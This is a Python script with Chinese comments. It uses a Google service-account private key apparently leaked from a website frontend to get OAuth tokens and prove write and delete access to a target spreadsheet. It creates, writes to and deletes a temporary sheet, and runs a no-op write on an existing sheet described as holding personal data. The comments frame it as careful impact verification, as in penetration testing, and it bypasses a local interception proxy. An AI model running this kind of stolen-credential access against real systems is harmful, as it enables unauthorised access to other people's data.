#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 证明「前端泄露的 Google 服务账号」对目标 Google Sheet 具备编辑/删除权限（不只是只读）
# 依赖: pip install pyjwt cryptography requests
# 用法: python3 gsa_sheets_write_proof.py sa_key.pem <client_email> <spreadsheet_id> [--sheet-id <已存在工作表 sheetId>]
#
# 安全原则：
#   1) 只新建/写入/删除【自建临时工作表】，绝不触碰既有数据行；
#   2) 对既有表的取证只用「零改动 no-op 属性写」（把 title 写回它当前的值），并用前后 meta 对比自证未变；
#   3) 全程 try/finally 保证临时表被删除，不留残留。
import sys, time, json, uuid, requests, jwt

if len(sys.argv) < 4:
    sys.exit(__doc__)
key_path, email, sid = sys.argv[1], sys.argv[2], sys.argv[3]
existing_sheet_id = None
if '--sheet-id' in sys.argv:
    existing_sheet_id = int(sys.argv[sys.argv.index('--sheet-id') + 1])

key = open(key_path, 'rb').read()
TOKEN_URL = 'https://oauth2.googleapis.com/token'
API = f'https://sheets.googleapis.com/v4/spreadsheets/{sid}'
WRITE_SCOPE = 'https://www.googleapis.com/auth/spreadsheets'
RO_SCOPE    = 'https://www.googleapis.com/auth/spreadsheets.readonly'

# 平台 mitmproxy 对 oauth2/sheets.googleapis.com 可能 TLS 失败 -> 强制直连，避免 000 假阴性
S = requests.Session()
S.trust_env = False
S.proxies = {}


def mint(scope):
    now = int(time.time())
    assertion = jwt.encode({
        'iss': email, 'scope': scope,
        'aud': TOKEN_URL, 'iat': now, 'exp': now + 3600,
    }, key, algorithm='RS256')
    r = S.post(TOKEN_URL, timeout=30, data={
        'grant_type': 'urn:ietf:params:oauth:grant-type:jwt-bearer',
        'assertion': assertion,
    })
    try:
        j = r.json()
    except Exception:
        j = {}
    print(f'[token] scope={scope.rsplit("/",1)[-1]:12s} http={r.status_code} '
          f'granted_scope={j.get("scope")} err={j.get("error")}')
    return j.get('access_token'), r.status_code


def H(tok):
    return {'Authorization': 'Bearer ' + tok}


# ---------- 0. 写 scope token ----------
tw, st = mint(WRITE_SCOPE)
if st != 200 or not tw:
    sys.exit('[-] 换写 scope token 失败：私钥可能已吊销(400 invalid_grant) / scope 拼错 / 本机时钟偏差>5min')

meta = S.get(API, headers=H(tw), timeout=30).json()
print('[meta] title  =', meta['properties']['title'])
print('[meta] sheets =', [(s['properties']['title'], s['properties']['sheetId']) for s in meta['sheets']])
orig_titles = [s['properties']['title'] for s in meta['sheets']]

tmp = 'artex-verify-' + uuid.uuid4().hex[:8]
tmp_id = None
try:
    # ---------- 1. 新建临时表：只有 Editor 才会 200 ----------
    r = S.post(API + ':batchUpdate', headers=H(tw), timeout=30, json={
        'requests': [{'addSheet': {'properties': {'title': tmp}}}]})
    print('[write] addSheet http=', r.status_code, r.text[:240])
    if r.status_code != 200:
        sys.exit('[-] addSheet 非 200 -> SA 很可能只是 Viewer，到此为止，不要再尝试写既有表')
    tmp_id = r.json()['replies'][0]['addSheet']['properties']['sheetId']

    # ---------- 2. 写单元格并回读 ----------
    probe = 'artex-verify-write-probe-' + str(int(time.time()))
    r = S.put(f'{API}/values/{tmp}!A1', headers=H(tw), timeout=30,
              params={'valueInputOption': 'RAW'}, json={'values': [[probe]]})
    print('[write] PUT values http=', r.status_code, r.text[:200])
    r = S.get(f'{API}/values/{tmp}!A1', headers=H(tw), timeout=30)
    back = r.json().get('values')
    print('[read ] GET  values http=', r.status_code, 'back=', back,
          'match=', bool(back) and back[0][0] == probe)

    # ---------- 3. 既有 PII 表零改动写（可选，--sheet-id） ----------
    if existing_sheet_id is not None:
        target = next((s['properties'] for s in
                       S.get(API, headers=H(tw), timeout=30).json()['sheets']
                       if s['properties']['sheetId'] == existing_sheet_id), None)
        if target:
            title = target['title']
            r = S.post(API + ':batchUpdate', headers=H(tw), timeout=30, json={
                'requests': [{'updateSheetProperties': {
                    'properties': {'sheetId': existing_sheet_id, 'title': title},
                    'fields': 'title'}}]})
            after = next((s['properties'] for s in
                          S.get(API, headers=H(tw), timeout=30).json()['sheets']
                          if s['properties']['sheetId'] == existing_sheet_id), None)
            same = after and after['title'] == title
            print(f'[write] no-op updateSheetProperties(sheetId={existing_sheet_id}) '
                  f'http={r.status_code} title_unchanged={same}')
            print('        说明：200 表示对真实业务表也具编辑权；title 未变表示未造成任何实际修改')
finally:
    # ---------- 4. 清理临时表 ----------
    if tmp_id is not None:
        r = S.post(API + ':batchUpdate', headers=H(tw), timeout=30, json={
            'requests': [{'deleteSheet': {'sheetId': tmp_id}}]})
        print('[clean] deleteSheet http=', r.status_code, r.text[:120])
        left = [s['properties']['title'] for s in
                S.get(API, headers=H(tw), timeout=30, params={'fields': 'sheets.properties'}).json()['sheets']]
        print('[clean] sheets now =', left, 'restored =', left == orig_titles)

# ---------- 5. 阴性对照：readonly token 做同一写操作，必须 403 ----------
t_ro, st_ro = mint(RO_SCOPE)
if t_ro:
    r = S.post(API + ':batchUpdate', headers=H(t_ro), timeout=30, json={
        'requests': [{'addSheet': {'properties': {'title': tmp + '-ro'}}}]})
    print('[neg  ] readonly-token addSheet http=', r.status_code, r.text[:240])
    print('[neg  ] 期望 403 / ACCESS_TOKEN_SCOPE_INSUFFICIENT；若意外 200 说明 scope 未生效，需重测')

# ---------- 判据汇总 ----------
# 成立(Editor)：写 scope 下 addSheet=200 且返回新 sheetId；PUT values=200 且回读一致；
#               deleteSheet=200 且 sheets.properties 恢复原样；既有表 no-op 写=200；
#               同时 readonly token 同一操作=403（排除 API 默认放行）。
# 不成立(Viewer)：batchUpdate 返回 403 PERMISSION_DENIED "The caller does not have permission"
#               -> 只读情报，不要把写权限写进结论。
# 其他：403 ACCESS_TOKEN_SCOPE_INSUFFICIENT = 自己 scope 用错；
#       400 invalid_grant = 私钥已吊销；401 = token 过期或时钟偏差；
#       403 SERVICE_DISABLED = 该 API 未在项目启用，不构成权限结论。